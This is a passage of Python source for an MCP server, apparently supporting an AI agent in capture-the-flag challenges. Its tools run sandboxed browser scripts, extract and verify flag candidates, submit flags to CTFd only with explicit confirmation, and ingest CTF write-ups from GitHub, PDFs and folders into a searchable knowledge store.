        p.chromium.launch(headless=True, args=["--no-sandbox",
                          "--disable-dev-shm-usage"])

    The challenge target is available as the CHALLENGE_TARGET environment
    variable. Network is offline by default; pass network="host" for a local
    target or "bridge" for an external target.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        if relative_path and not code:
            workspace = Path(challenge["workspace"]).resolve()
            candidate = (workspace / relative_path).resolve()
            if not str(candidate).startswith(str(workspace) + os.sep):
                return _error("invalid_path", "relative_path escapes the challenge workspace")
            if not candidate.is_file():
                return _error("not_found", f"browser script not found: {relative_path}")
            code = candidate.read_text(encoding="utf-8", errors="replace")
        if not code.strip():
            return _error(
                "empty_browser_script",
                "Provide code=... or relative_path=... for the browser script.",
            )
        if len(code) > runtime.settings.browser_max_code_chars:
            return _error(
                "browser_script_too_large",
                f"Code exceeds {runtime.settings.browser_max_code_chars} characters.",
            )
        runner = BrowserRunner(runtime.settings)
        result = runner.run(
            challenge,
            code=code,
            filename=filename,
            timeout_seconds=timeout_seconds,
            network=network,
            env={
                "CHALLENGE_TARGET": challenge.get("target", "") or "",
                "CHALLENGE_ID": challenge_id,
            },
        )
        combined = f"{result['stdout']}\n{result['stderr']}"
        persisted = _persist_text_candidates(
            runtime, challenge, combined, source=f"browser:{result['run_id']}"
        )
        runtime.db.add_finding(
            challenge_id,
            kind="browser_run",
            value=result["filename"],
            source=f"browser:{result['run_id']}",
            confidence=0.9,
            metadata={
                "exit_code": result["exit_code"],
                "timed_out": result["timed_out"],
                "network": result["network"],
                "duration_ms": result["duration_ms"],
                "run_dir": result["run_dir"],
                "artifacts": result["artifacts"],
                "image": result["image"],
            },
        )
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "browser": {
                **{k: v for k, v in result.items() if k not in {"stdout", "stderr"}},
                "stdout": result["stdout"][: 50_000],
                "stderr": result["stderr"][: 20_000],
                "stdout_truncated": len(result["stdout"]) > 50_000,
                "stderr_truncated": len(result["stderr"]) > 20_000,
            },
            "candidates": persisted["candidates"],
            "verifications": persisted["verifications"],
            "clues": persisted["clues"],
        }
    except BrowserError as exc:
        return _error(
            "browser_failed",
            str(exc),
            hint="Build the browser image with docker/browser/build.sh",
        )
    except Exception as exc:
        LOG.exception("browser_automation failed")
        return _error("browser_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def extract_flags(
    challenge_id: str,
    text: str = "",
    relative_path: str = "",
    source: str = "tool_output",
    verify_candidates: bool = True,
) -> dict[str, Any]:
    """Extract flags from text, a tool output, or an attachment.

    Supports custom challenge formats plus flag/CTF/HTB/picoCTF-style prefixes
    and recursive base64/hex/URL/ROT decoding. Candidates are persisted.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        if relative_path:
            path = resolve_attachment(challenge, relative_path)
            raw = scan_file(
                path, flag_regex=challenge.get("flag_regex", ""),
                source=source or f"attachment:{path.name}",
                extra_patterns=runtime.settings.flag_patterns_list,
            )
            verifications = _record_candidates(runtime.db, runtime.settings, challenge, raw)
            return {"ok": True, "challenge_id": challenge_id, "candidates": raw,
                    "verifications": verifications if verify_candidates else []}
        if not text:
            return _error("missing_input", "Provide text or relative_path.")
        result = _persist_text_candidates(runtime, challenge, text[:2_000_000], source)
        return {"ok": True, "challenge_id": challenge_id, "source": source, **result}
    except Exception as exc:
        LOG.exception("extract_flags failed")
        return _error("extract_failed", str(exc))


@mcp.tool()
def analyze_tool_results(
    challenge_id: str,
    text: str,
    source: str = "external_tool",
    verify_candidates: bool = True,
) -> dict[str, Any]:
    """Analyze an external MCP/tool output for flags, clues, and next actions.

    Use this after Ghidra, IDA, x64dbg, AdStrike, HexStrike, or a manual tool
    call. Results are persisted, and strong candidates are scored against
    artifact evidence.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        if not text:
            return _error("empty_output", "text is required.")
        text = text[:2_000_000]
        result = _persist_text_candidates(runtime, challenge, text, source)
        decoded = decode_text(text[:100_000], depth=1)[:10]
        related = _related_knowledge(runtime, challenge, text[:1000], limit=3)
        next_actions = []
        if result["candidates"]:
            next_actions.append("verify_flag for each candidate")
        if result["clues"].get("base64") or result["clues"].get("hex"):
            next_actions.append("extract_flags on the encoded tokens or decode_blob")
        if related:
            next_actions.append("review related_knowledge for a matching technique")
        if not result["candidates"]:
            next_actions.append("record interesting offsets/functions as findings and continue")
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "source": source,
            **result,
            "decoded_preview": decoded,
            "related_knowledge": related,
            "next_actions": next_actions,
        }
    except Exception as exc:
        LOG.exception("analyze_tool_results failed")
        return _error("tool_result_failed", str(exc))


@mcp.tool()
def record_finding(
    challenge_id: str,
    kind: str,
    value: str,
    source: str = "",
    confidence: float = 0.6,
    metadata: dict | None = None,
    sensitive: bool = False,
    technique: str = "",
    evidence: str = "",
) -> dict[str, Any]:
    """Persist a finding from any source (decompiler function, memory offset, HTTP response).

    Use `kind="flag_candidate"` for a suspected flag; it is also added to the
    candidate store and scored on the next verification. Set `sensitive=true`
    for machineKeys, hashes, passwords or tokens so reports redact the value.
    `technique` and `evidence` are convenience fields stored in metadata.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        if not value or len(value) > 100_000:
            return _error("invalid_value", "value must be 1-100000 characters.")
        if not 0 <= confidence <= 1:
            return _error("invalid_confidence", "confidence must be 0-1.")
        value = value.strip()
        meta = dict(metadata or {})
        if technique:
            meta["technique"] = technique
        if evidence:
            meta["evidence"] = evidence
        if sensitive:
            meta["sensitive"] = True
        if kind in ("flag", "flag_candidate", "candidate"):
            candidate = runtime.db.add_candidate(
                challenge["id"], value=value, source=source, method=kind,
                confidence=confidence, evidence=[{"source": source, "kind": kind, "metadata": meta}],
            )
            # Also persist a finding so write-ups and evidence scoring see the
            # candidate even when no autonomous run produced it.
            runtime.db.add_finding(
                challenge["id"],
                kind="flag_candidate",
                value=value,
                source=source,
                confidence=confidence,
                metadata=meta,
            )
            verification = verify(runtime.db, runtime.settings, challenge, value, source=source, method=kind)
            related = _related_knowledge(runtime, challenge, f"{kind} {source}", limit=3)
            return {
                "ok": True,
                "challenge_id": challenge_id,
                "candidate": candidate,
                "verification": verification,
                "related_knowledge": related,
            }
        finding_id = runtime.db.add_finding(
            challenge["id"], kind=kind, value=value, source=source,
            confidence=confidence, metadata=meta,
        )
        related = _related_knowledge(runtime, challenge, f"{kind} {value[:500]} {source}", limit=3)
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "finding_id": finding_id,
            "duplicate": finding_id is None,
            "related_knowledge": related,
        }
    except Exception as exc:
        LOG.exception("record_finding failed")
        return _error("record_failed", str(exc))


@mcp.tool()
def list_findings(challenge_id: str, kind: str = "", limit: int = 100) -> dict[str, Any]:
    """List persisted findings and flag candidates for a challenge."""
    runtime = get_runtime()
    try:
        _challenge(runtime.db, challenge_id)
        findings = runtime.db.list_findings(challenge_id, limit=min(limit, 500), kind=kind)
        return {
            "ok": True, "challenge_id": challenge_id, "count": len(findings),
            "findings": findings, "candidates": candidate_list(runtime.db, challenge_id),
        }
    except Exception as exc:
        return _error("list_failed", str(exc))


def _finalize_verified_result(
    runtime: Runtime, challenge_id: str, result: dict[str, Any]
) -> dict[str, Any]:
    """Run the post-verification hooks shared by every verified path."""
    if result.get("status") != "verified":
        return result
    store = PlaybookStore(runtime.settings)
    try:
        result["attempts_marked_verified"] = store.mark_attempts_verified(
            challenge_id, verified=True
        )
    except Exception:
        LOG.exception("Could not mark attempt feedback as verified")
    try:
        result["knowledge_update"] = learn_from_solve_record(
            store,
            runtime.db,
            challenge_id,
            evidence=str(result.get("reason") or "Verified flag."),
        )
    except Exception:
        LOG.exception("Automatic knowledge capture failed")
        result["knowledge_update"] = {"ok": False, "error": "learning_failed"}
    return result


@mcp.tool()
def verify_flag(
    challenge_id: str,
    candidate: str = "",
    source: str = "",
    method: str = "",
    submit: bool = False,
    confirm: bool = False,
    flag: str = "",
    evidence: str = "",
) -> dict[str, Any]:
    """Validate a candidate format and score it against local artifact evidence.

    ``flag`` is an alias for ``candidate``. ``evidence`` is free-form
    corroboration stored with the verification record (raw service response,
    command transcript, offset, ...).

    Without a platform/service response, the strongest result is
    `strong_candidate`. Set submit=true only when CTF_HUNTER_CTFD_URL/token and
    the challenge's platform_id are configured; confirm=true is mandatory and
    consumes an attempt. For a challenge whose own service confirms the flag,
    use `record_service_acceptance` instead.
    """
    value = (candidate or flag or "").strip()
    if not value:
        return _error("missing_candidate", "Provide candidate=... or flag=...")
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        platform_status = ""
        platform = ""
        extra_evidence = []
        if evidence.strip():
            extra_evidence.append(
                {
                    "type": "evidence",
                    "source": source or "verify_flag",
                    "value": evidence[:4000],
                }
            )
        if submit:
            if not confirm:
                return _error("confirmation_required", "confirm=true is required for a CTFd submission.")
            if not challenge.get("platform_id"):
                return _error("missing_platform_id", "Challenge has no platform_id for CTFd verification.")
            submission = submit_ctfd(runtime.settings, challenge["platform_id"], value)
            platform_status = submission.get("platform_status", "")
            platform = "ctfd"
            if not submission.get("ok") and platform_status not in ("incorrect",):
                result = verify(
                    runtime.db, runtime.settings, challenge, value,
                    source=source, method=method, evidence=extra_evidence,
                )
                result["submission"] = submission
                return {"ok": False, "challenge_id": challenge_id, **result}
        result = verify(
            runtime.db, runtime.settings, challenge, value,
            source=source, method=method, platform=platform,
            platform_status=platform_status, evidence=extra_evidence,
        )
        result = _finalize_verified_result(runtime, challenge_id, result)
        return {"ok": True, "challenge_id": challenge_id, **result}
    except Exception as exc:
        LOG.exception("verify_flag failed")
        return _error("verify_failed", str(exc))


@mcp.tool()
def record_service_acceptance(
    challenge_id: str,
    candidate: str,
    response: str,
    source: str = "",
    method: str = "",
) -> dict[str, Any]:
    """Mark a flag verified when the challenge service itself settled it.

    Use this for instanced challenges whose `submit` command returns
    ``{"settled": true, "flag": "..."}`` instead of a CTFd scoreboard. The raw
    response is hashed and stored as evidence; the call is rejected unless the
    response contains ``settled``/``accepted``/``verified`` = true, or a
    ``flag`` field equal to the candidate. This is intentionally explicit: a
    bare flag-shaped string is still only a candidate.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        value = (candidate or "").strip()
        if not value:
            return _error("missing_candidate", "candidate is required")
        text = response if isinstance(response, str) else json.dumps(response, ensure_ascii=False)
        parsed: dict[str, Any] = {}
        try:
            loaded = json.loads(text)
            parsed = loaded if isinstance(loaded, dict) else {}
        except (TypeError, ValueError):
            parsed = {}
        def _truthy(value: Any) -> bool:
            return value is True or str(value).strip().lower() in {
                "true", "1", "yes", "accepted", "settled", "verified", "correct",
            }

        accepted = any(
            _truthy(parsed.get(key))
            for key in ("settled", "accepted", "verified", "correct")
        )
        if not accepted and str(parsed.get("flag") or "").strip() == value:
            accepted = True
        if not accepted:
            extracted = extract_service_acceptance(text)
            if extracted and extracted.get("candidate") == value:
                accepted = True
                text = extracted["response"]
        if not accepted:
            return _error(
                "not_accepted",
                "The response does not contain settled/accepted/verified=true "
                "or a matching flag field. A flag-shaped string alone is not acceptance.",
            )
        digest = hashlib.sha256(text.encode("utf-8", "replace")).hexdigest()
        extra = [
            {
                "type": "service_acceptance",
                "source": source or "challenge_service",
                "sha256": digest,
                "response": text[:4000],
            }
        ]
        result = verify(
            runtime.db,
            runtime.settings,
            challenge,
            value,
            source=source or "challenge_service",
            method=method or "challenge service submit",
            platform="challenge_service",
            platform_status="settled",
            evidence=extra,
        )
        result = _finalize_verified_result(runtime, challenge_id, result)
        result["service_response_sha256"] = digest
        return {"ok": True, "challenge_id": challenge_id, **result}
    except Exception as exc:
        LOG.exception("record_service_acceptance failed")
        return _error("service_acceptance_failed", str(exc))


@mcp.tool()
def submit_flag_ctfd(
    challenge_id: str,
    flag: str,
    confirm: bool = False,
    allow_placeholder: bool = False,
) -> dict[str, Any]:
    """Submit a flag to CTFd using the challenge's configured platform_id.

    This consumes a real attempt. It requires confirm=true and configured
    credentials. Placeholder/local verification challenges are refused unless
    `allow_placeholder=true` is explicitly set. The official response is the
    only source of `verified`.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        if not confirm:
            return _error("confirmation_required", "confirm=true is required.")
        if not challenge.get("platform_id"):
            return _error("missing_platform_id", "Challenge has no platform_id.")
        submission = submit_ctfd(
            runtime.settings,
            challenge["platform_id"],
            flag,
            challenge_name=challenge.get("name", ""),
            allow_placeholder=allow_placeholder,
        )
        if not submission.get("ok") and submission.get("platform_status") not in ("incorrect",):
            return {
                "ok": False,
                "challenge_id": challenge_id,
                "submission": submission,
                "error": {
                    "code": "ctfd_submission_failed",
                    "message": "CTFd submission did not complete.",
                    "hint": submission.get("error", ""),
                },
            }
        result = verify(
            runtime.db, runtime.settings, challenge, flag,
            source="ctfd", method="platform_submission",
            platform="ctfd", platform_status=submission.get("platform_status", ""),
        )
        if result.get("status") == "verified":
            store = PlaybookStore(runtime.settings)
            try:
                result["attempts_marked_verified"] = store.mark_attempts_verified(
                    challenge_id, verified=True
                )
            except Exception:
                LOG.exception("Could not mark attempt feedback as verified")
            try:
                result["knowledge_update"] = learn_from_solve_record(
                    store,
                    runtime.db,
                    challenge_id,
                    evidence=str(result.get("reason") or "Platform-verified flag."),
                )
            except Exception:
                LOG.exception("Automatic knowledge capture failed")
                result["knowledge_update"] = {"ok": False, "error": "learning_failed"}
        return {"ok": True, "challenge_id": challenge_id, "submission": submission, **result}
    except Exception as exc:
        LOG.exception("submit_flag_ctfd failed")
        return _error("submission_failed", str(exc))


@mcp.tool()
def list_flag_candidates(challenge_id: str) -> dict[str, Any]:
    """List ranked, deduplicated flag candidates and their verification status."""
    runtime = get_runtime()
    try:
        _challenge(runtime.db, challenge_id)
        items = candidate_list(runtime.db, challenge_id)
        verified = runtime.db.latest_verified(challenge_id)
        return {
            "ok": True, "challenge_id": challenge_id, "count": len(items),
            "verified_flag": verified["value"] if verified else "",
            "candidates": items,
        }
    except Exception as exc:
        return _error("list_failed", str(exc))


# ================================================================ knowledge
@mcp.tool()
def index_knowledge() -> dict[str, Any]:
    """Index knowledge/playbooks/*.json and knowledge/writeups/*.md for RAG."""
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        return {"ok": True, **store.index_knowledge_dir()}
    except Exception as exc:
        LOG.exception("index_knowledge failed")
        return _error("index_failed", str(exc))


@mcp.tool()
def validate_playbook(playbook: dict) -> dict[str, Any]:
    """Validate a public-schema playbook without saving it.

    Checks categories, phase names, provenance, placeholders, unredacted flags,
    credentials, and verification status.
    """
    try:
        return validate_playbook_data(playbook)
    except Exception as exc:
        LOG.exception("validate_playbook failed")
        return _error("validation_failed", str(exc))


@mcp.tool()
def ingest_github_repository(
    repository: str,
    limit: int = 25,
    category: str = "",
    force_category: str = "",
    mode: str = "auto",
    include: str = "",
    include_scripts: bool = False,
    include_documents: bool = True,
    max_document_mb: int = 50,
    ocr: str = "auto",
    include_release_assets: bool = False,
    max_release_assets: int = 10,
    dry_run: bool = False,
    reset: bool = False,
    refresh: bool = False,
) -> dict[str, Any]:
    """Extract playbooks from a local checkout or shallow-clone a GitHub repo.

    ``mode=auto`` treats ``ctf-*`` handbook directories as technique sources
    and everything else as challenge write-ups. ``limit=0`` processes all
    candidates. Checkpoints make repeated calls resumable; ``refresh`` fetches
    the latest commit before processing.
    """
    runtime = get_runtime()
    if mode not in {"auto", "writeup", "technique"}:
        return _error("invalid_mode", "mode must be auto, writeup, or technique")
    store = PlaybookStore(runtime.settings)
    job_id = store.start_ingest_job(
        "ingest_github_repository",
        kind="github_repository",
        params={
            "repository": repository, "category": category, "mode": mode,
            "limit": limit, "refresh": refresh, "reset": reset,
        },
    )
    try:
        source = Path(repository).expanduser()
        cloned = False
        folder_prefix = ""
        repository_url = repository
        if repository.startswith(("http://", "https://")):
            repository_url, folder_prefix = split_github_folder_url(repository)
            if not repository_url.startswith("https://github.com/"):
                store.finish_ingest_job(job_id, "failed", failed=1, error="invalid_repository")
                return _error("invalid_repository", "only https://github.com URLs are supported")
            if folder_prefix and not include:
                include = f"{folder_prefix}/*"
            source = clone_github_repository(
                repository_url,
                runtime.settings.data_dir / "ingestion" / "repos",
                refresh=refresh,
            )
            cloned = True
        report = ingest_repository(
            store,
            source,
            limit=max(0, int(limit)),
            category=category,
            force_category=force_category,
            mode=mode,
            include=include,
            include_scripts=include_scripts,
            include_documents=include_documents,
            max_document_mb=max(1, min(int(max_document_mb), 500)),
            ocr=ocr,
            dry_run=dry_run,
            reset=reset,
        )
        if include_release_assets and repository_url.startswith(("http://", "https://")):
            release_report = ingest_github_release_assets(
                store,
                repository_url,
                max_assets=max(1, min(int(max_release_assets), 50)),
                max_document_mb=max(1, min(int(max_document_mb), 500)),
                category=category,
                force_category=force_category,
                mode="writeup",
                ocr=ocr,
                dry_run=dry_run,
                reset=reset,
                token=runtime.settings.github_token or "",
            )
            report["release_assets"] = release_report
            report["ok"] = bool(report.get("ok", False) and release_report.get("ok", False))
            report["release_totals"] = release_report.get("totals", {})
        store.finish_ingest_job(
            job_id,
            "completed" if report.get("ok", False) else "partial",
            total=int(report.get("discovered", 0) or 0),
            processed=int(report.get("candidates", 0) or 0),
            ingested=sum(int(report.get(key, 0) or 0) for key in ("imported", "updated", "writeups")),
            skipped=sum(int(report.get(key, 0) or 0) for key in ("cached", "duplicates", "near_duplicates")),
            failed=len(report.get("errors", []) or []),
            progress={"repository": report.get("repository", "")},
        )
        return {
            "ok": report.get("ok", False),
            "cloned": cloned,
            "repository_url": repository_url,
            "github_folder": folder_prefix,
            "job_id": job_id,
            **report,
        }
    except PlaybookError as exc:
        store.finish_ingest_job(job_id, "failed", failed=1, error=str(exc)[:500])
        return _error("ingestion_rejected", str(exc))
    except Exception as exc:
        store.finish_ingest_job(job_id, "failed", failed=1, error=str(exc)[:500])
        LOG.exception("ingest_github_repository failed")
        return _error("ingestion_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def ingest_github_account(
    account: str,
    max_repos: int = 10,
    limit_per_repo: int = 10,
    max_repo_kb: int = 50000,
    category: str = "",
    force_category: str = "",
    mode: str = "auto",
    include: str = "",
    include_scripts: bool = False,
    include_documents: bool = True,
    max_document_mb: int = 50,
    ocr: str = "auto",
    dry_run: bool = False,
    reset: bool = False,
    refresh: bool = False,
) -> dict[str, Any]:
    """Discover and ingest likely CTF write-up repositories for a GitHub account.

    Filters forks/archived/large/tooling repositories, prioritizes CTF/write-up
    names and descriptions, and delegates each repo to the resumable importer.
    ``refresh`` fetches each existing checkout before processing.
    """
    runtime = get_runtime()
    if mode not in {"auto", "writeup", "technique"}:
        return _error("invalid_mode", "mode must be auto, writeup, or technique")
    store = PlaybookStore(runtime.settings)
    job_id = store.start_ingest_job(
        "ingest_github_account",
        kind="github_account",
        params={"account": account, "max_repos": max_repos, "category": category, "mode": mode},
    )
    try:
        report = ingest_github_account(
            store,
            account,
            max_repos=max(1, min(int(max_repos), 30)),
            limit_per_repo=max(0, int(limit_per_repo)),
            max_repo_kb=max(1024, int(max_repo_kb)),
            category=category,
            force_category=force_category,
            mode=mode,
            include=include,
            include_scripts=include_scripts,
            include_documents=include_documents,
            max_document_mb=max(1, min(int(max_document_mb), 500)),
            ocr=ocr,
            dry_run=dry_run,
            reset=reset,
            refresh=refresh,
            token=runtime.settings.github_token or "",
        )
        totals = report.get("totals", {}) if isinstance(report, dict) else {}
        store.finish_ingest_job(
            job_id,
            "completed" if report.get("ok", False) else "partial",
            total=int(report.get("repos_discovered", 0) or 0),
            processed=int(report.get("repos_ingested", 0) or 0),
            ingested=sum(int(totals.get(key, 0) or 0) for key in ("imported", "updated", "writeups")),
            skipped=sum(int(totals.get(key, 0) or 0) for key in ("cached", "duplicates")),
            failed=len(report.get("errors", []) or []),
            progress={"account": account, "repos_discovered": report.get("repos_discovered", 0)},
        )
        if isinstance(report, dict):
            report["job_id"] = job_id
        return report
    except PlaybookError as exc:
        store.finish_ingest_job(job_id, "failed", failed=1, error=str(exc)[:500])
        return _error("account_ingestion_rejected", str(exc))
    except Exception as exc:
        store.finish_ingest_job(job_id, "failed", failed=1, error=str(exc)[:500])
        LOG.exception("ingest_github_account failed")
        return _error("account_ingestion_failed", f"{type(exc).__name__}: {exc}")


def _ingest_document_report(
    source: str,
    *,
    expected_format: str = "",
    category: str = "",
    force_category: str = "",
    mode: str = "writeup",
    ocr: str = "auto",
    max_document_mb: int = 50,
    dry_run: bool = False,
    reset: bool = False,
) -> dict[str, Any]:
    runtime = get_runtime()
    store = PlaybookStore(runtime.settings)
    value = (source or "").strip()
    if not value:
        raise PlaybookError("a local path or http(s) URL is required")
    if value.startswith(("http://", "https://")):
        return ingest_url(
            store,
            value,
            category=category,
            force_category=force_category,
            mode=mode,
            expected_format=expected_format,
            ocr=ocr,
            max_document_mb=max_document_mb,
            dry_run=dry_run,
            reset=reset,
        )
    path = Path(value).expanduser()
    if path.is_dir():
        raise PlaybookError("source is a folder; use ingest_local_folder")
    detected = detect_document_format(path=path)
    if expected_format and detected != expected_format:
        raise PlaybookError(
            f"expected {expected_format} but detected {detected or 'unknown'}"
        )
    return ingest_document_path(
        store,
        path,
        category=category,
        force_category=force_category,
        mode=mode,
        ocr=ocr,
        max_document_mb=max_document_mb,
        dry_run=dry_run,
        reset=reset,
    )


@mcp.tool()
def ingest_pdf(
    path: str,
    category: str = "",
    force_category: str = "",
    ocr: str = "auto",
    max_document_mb: int = 50,
    dry_run: bool = False,
    refresh: bool = False,
) -> dict[str, Any]:
    """Ingest a local or public PDF write-up, preserving page references.

    ``ocr=auto`` uses Tesseract only when text extraction is insufficient and
    the OCR binaries are installed. ``refresh=true`` re-extracts even when the
    file hash is unchanged.
    """
    try:
        return _ingest_document_report(
            path,
            expected_format="pdf",
            category=category,
            force_category=force_category,
            mode="writeup",
            ocr=ocr,
            max_document_mb=max(1, min(int(max_document_mb), 500)),
            dry_run=dry_run,
            reset=refresh,
        )
    except PlaybookError as exc:
        return _error("pdf_ingestion_rejected", str(exc))
    except Exception as exc:
        LOG.exception("ingest_pdf failed")
        return _error("pdf_ingestion_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def ingest_html(
    path: str,
    category: str = "",
    force_category: str = "",
    max_document_mb: int = 50,
    dry_run: bool = False,
    refresh: bool = False,
) -> dict[str, Any]:
    """Ingest a local or public HTML write-up with boilerplate removal."""
    try:
        return _ingest_document_report(
            path,
            expected_format="html",
            category=category,
            force_category=force_category,
            mode="writeup",
            max_document_mb=max(1, min(int(max_document_mb), 500)),
            dry_run=dry_run,
            reset=refresh,
        )
    except PlaybookError as exc:
        return _error("html_ingestion_rejected", str(exc))
    except Exception as exc:
        LOG.exception("ingest_html failed")
        return _error("html_ingestion_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def ingest_document(
    source: str,
    category: str = "",
    force_category: str = "",
    mode: str = "writeup",
    ocr: str = "auto",
    max_document_mb: int = 50,
    dry_run: bool = False,
    refresh: bool = False,
) -> dict[str, Any]:
    """Auto-detect and ingest one PDF, HTML, Markdown, or notebook document."""
    if mode not in {"auto", "writeup", "technique"}:
        return _error("invalid_mode", "mode must be auto, writeup, or technique")
    try:
        return _ingest_document_report(
            source,
            category=category,
            force_category=force_category,
            mode=mode,
            ocr=ocr,
            max_document_mb=max(1, min(int(max_document_mb), 500)),
            dry_run=dry_run,
            reset=refresh,
        )
    except PlaybookError as exc:
        return _error("document_ingestion_rejected", str(exc))
    except Exception as exc:
        LOG.exception("ingest_document failed")
        return _error("document_ingestion_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def ingest_local_folder(
    folder: str,
    category: str = "",
    force_category: str = "",
    mode: str = "auto",
    include: str = "",
    limit: int = 50,
    include_documents: bool = True,
    include_scripts: bool = False,
    ocr: str = "auto",
    max_document_mb: int = 50,
    dry_run: bool = False,
    refresh: bool = False,
) -> dict[str, Any]:
    """Ingest every supported write-up in a local folder using its checkpoint."""
    if mode not in {"auto", "writeup", "technique"}:
        return _error("invalid_mode", "mode must be auto, writeup, or technique")
    runtime = get_runtime()
    store = PlaybookStore(runtime.settings)
    job_id = store.start_ingest_job(
        "ingest_local_folder",
        kind="folder",
        params={"folder": folder, "category": category, "mode": mode, "limit": limit},
    )
    try:
        report = ingest_folder(
            store,
            folder,
            category=category,
            force_category=force_category,
            mode=mode,
            include=include,
            limit=max(0, int(limit)),
            include_documents=include_documents,
            include_scripts=include_scripts,
            ocr=ocr,
            max_document_mb=max(1, min(int(max_document_mb), 500)),
            dry_run=dry_run,
            reset=refresh,
        )
        report["job_id"] = job_id
        ingested_count = sum(int(report.get(key, 0) or 0)
                             for key in ("imported", "updated", "writeups"))
        store.finish_ingest_job(
            job_id,
            "completed" if report.get("ok", True) else "partial",
            total=int(report.get("discovered", 0) or 0),
            processed=int(report.get("candidates", 0) or 0),
            ingested=ingested_count,
            skipped=sum(int(report.get(key, 0) or 0)
                        for key in ("cached", "duplicates", "near_duplicates")),
            failed=len(report.get("errors", []) or []),
            progress={"repository": report.get("repository", "")},
        )
        return report
    except PlaybookError as exc:
        store.finish_ingest_job(job_id, "failed", failed=1, error=str(exc)[:500])
        return _error("folder_ingestion_rejected", str(exc))
    except Exception as exc:
        store.finish_ingest_job(job_id, "failed", failed=1, error=str(exc)[:500])
        LOG.exception("ingest_local_folder failed")
        return _error("folder_ingestion_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def get_ingestion_status(limit: int = 10) -> dict[str, Any]:
    """Show document/repository checkpoints, formats, sources, and errors."""
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        result = ingestion_status_report(store, limit=max(1, min(int(limit), 50)))
        try:
            result["sources"] = list_source_records(store)
        except Exception as exc:  # noqa: BLE001
            result["sources_error"] = str(exc)
        try:
            result["writeup_registry"] = store.writeup_registry_stats()
            result["jobs"] = {
                "active": store.list_ingest_jobs(limit=50, active_only=True),
                "recent": store.list_ingest_jobs(limit=max(1, min(int(limit), 50))),
            }
        except Exception as exc:  # noqa: BLE001
            result["registry_jobs_error"] = str(exc)
        return result
    except Exception as exc:
        LOG.exception("get_ingestion_status failed")
        return _error("ingestion_status_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def list_ingest_jobs(
    limit: int = 20,
    status: str = "",
    active_only: bool = False,
) -> dict[str, Any]:
    """List ingestion jobs with owner, progress, and active/stale state.

    Every write-up batch, folder, repository, account, and source sync records
    an ``ingest_jobs`` row. ``owner`` identifies user@host:pid/thread; a
    running job whose heartbeat is older than two hours is reported as
    ``stale`` and excluded from ``active``.
    """
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        jobs = store.list_ingest_jobs(
            limit=max(1, min(int(limit), 200)),
            status=status,
            active_only=active_only,
        )
        active = store.list_ingest_jobs(limit=200, active_only=True)
        return {
            "ok": True,
            "count": len(jobs),
            "active_count": len(active),
            "jobs": jobs,
        }
    except Exception as exc:
        LOG.exception("list_ingest_jobs failed")
        return _error("job_list_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def prune_writeup_duplicates(
    dry_run: bool = True,
    confirm: bool = False,
    limit: int = 0,
) -> dict[str, Any]:
    """Prune documents belonging to duplicate-content write-up sources.

    Defaults to a safe dry run reporting groups, matched documents, and
    samples. Deletion requires ``dry_run=false`` and ``confirm=true``. The
    canonical source (prefers a URL, then more chunks, then oldest) is kept;
    duplicate registry rows remain with ``duplicate_of`` set, and source files
    on disk are never deleted.
    """
    if not dry_run and not confirm:
        return _error(
            "confirmation_required",
            "set dry_run=false and confirm=true to delete duplicate write-up documents",
        )
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        job_id = store.start_ingest_job(
            "prune_writeup_duplicates",
            kind="registry_prune",
            params={"dry_run": dry_run, "limit": limit, "confirm": confirm},
        )
        try:
            result = store.prune_writeup_duplicates(
                dry_run=dry_run, confirm=confirm, limit=limit
            )
        except Exception as exc:
            store.finish_ingest_job(job_id, "failed", failed=1, error=str(exc)[:500])
            raise
        total = int(result.get("duplicate_sources_to_prune", 0) or 0)
        removed = int(result.get("documents_removed", 0) or 0)
        store.finish_ingest_job(
            job_id,
            "completed",
            total=total,
            processed=total,
            skipped=total,
            ingested=0,
            progress={"documents_removed": removed, "dry_run": dry_run},
        )
        result["job_id"] = job_id
        return result
    except PlaybookError as exc:
        return _error("prune_rejected", str(exc))
    except Exception as exc:
        LOG.exception("prune_writeup_duplicates failed")
        return _error("prune_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def get_ingest_job(job_id: str = "") -> dict[str, Any]:
    """Show one ingestion job (default: the newest job) with live progress."""
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        job = store.get_ingest_job(job_id)
        if not job:
            return _error("job_not_found", f"ingest job not found: {job_id or '(latest)'}")
        return {"ok": True, "job": job}
    except Exception as exc:
        LOG.exception("get_ingest_job failed")
        return _error("job_status_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def lookup_writeup(
    url: str = "",
    text: str = "",
    title: str = "",
) -> dict[str, Any]:
    """Check the write-up registry by URL, content text, or title.

    Useful before ingesting to see whether a write-up is already known and
    which source owns it.
    """
    if not (url.strip() or text.strip() or title.strip()):
        return _error("missing_query", "provide url, text, or title")
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        result = store.lookup_writeup(url=url, text=text, title=title)
        return {"ok": True, **result}
    except Exception as exc:
        LOG.exception("lookup_writeup failed")
        return _error("lookup_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def writeup_registry_stats() -> dict[str, Any]:
